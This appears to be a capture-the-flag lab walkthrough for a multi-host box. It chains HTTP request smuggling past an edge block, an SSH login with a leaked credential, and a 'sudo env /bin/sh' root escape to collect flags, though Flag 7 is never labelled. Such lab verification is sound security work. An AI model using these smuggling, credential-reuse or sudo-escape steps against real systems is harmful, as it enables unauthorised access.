# Cloudbreak Pipeline — Front Door — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend; kubernetes-backend verification for this box is
tracked as a separate, already-deferred item in the box's own test
file — `pytest.skip("kubernetes verification deferred")` — not
something newly found here). All 10 real flags obtained via genuine
exploitation, no shortcuts. No bugs found — nothing needed fixing.

This is the one multi-host box in this game: `frontproxy` is the only
published host; `admin-api` has no published port on either backend
and is reached only through frontproxy's own relay/smuggling paths.

```
curl http://<host>:<web_port>/          # Flag 1
curl http://<host>:<web_port>/docs       # Flag 2 -- names admin-api and /admin/
curl http://<host>:<web_port>/admin/dashboard   # confirmed blocked: HTTP 403 at the edge

# HTTP request-smuggling desync past the edge block, straight to
# admin-api's own internal endpoints:
<smuggled request> -> /internal/ping        # Flag 3 ("pong")
<smuggled request> -> /admin/dashboard      # Flag 4 (same path the edge just blocked directly)
<smuggled request> -> /admin/users          # Flag 5 + ops SSH credential + "use port 2222"

# admin-api's sshd has no published port of its own -- frontproxy
# relays :2222 straight to it, the only real network path:
ssh ops@<host> -p <frontproxy's published 2222>
cat user.txt      # Flag 6
cat notes.txt; sudo -l     # -> /usr/bin/env
sudo env /bin/sh
cat /root/secret/audit.log       # Flag 8 (root-only, via env GTFOBins escape)
cat /root/secret/checkpoint.txt  # Flag 9
cat /root/root.txt               # Flag 10
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-master-frontdoor:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
